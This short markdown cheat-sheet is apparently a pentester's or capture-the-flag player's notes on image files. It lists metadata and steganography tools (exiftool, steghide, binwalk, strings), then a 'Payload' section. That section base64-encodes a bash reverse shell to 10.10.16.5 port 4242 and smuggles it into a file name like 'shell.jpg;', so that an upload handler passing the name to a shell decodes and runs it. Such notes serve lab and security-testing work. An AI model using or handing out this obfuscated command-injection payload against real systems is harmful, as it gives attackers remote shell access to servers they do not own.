# Extract
### Get metadata
`exiftool *.jpg`

### Get hidden data
`steghide extract -sf *.jpg`

### Identifying files and code embedded
`binwalk -h` binwalk might need additional dependency http://www.infotinks.com/binwalk-tutorial/

### Not intuitive, albeit it exists
`strings`

# Payload
### upload image to trigger command injection
```
echo -n "bash -c 'bash -i >& /dev/tcp/10.10.16.5/4242 0>&1'" | base64
touch 'shell.jpg; `echo YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNi41LzQyNDIgMD4mMSc= | base64 -d | bash `;'
```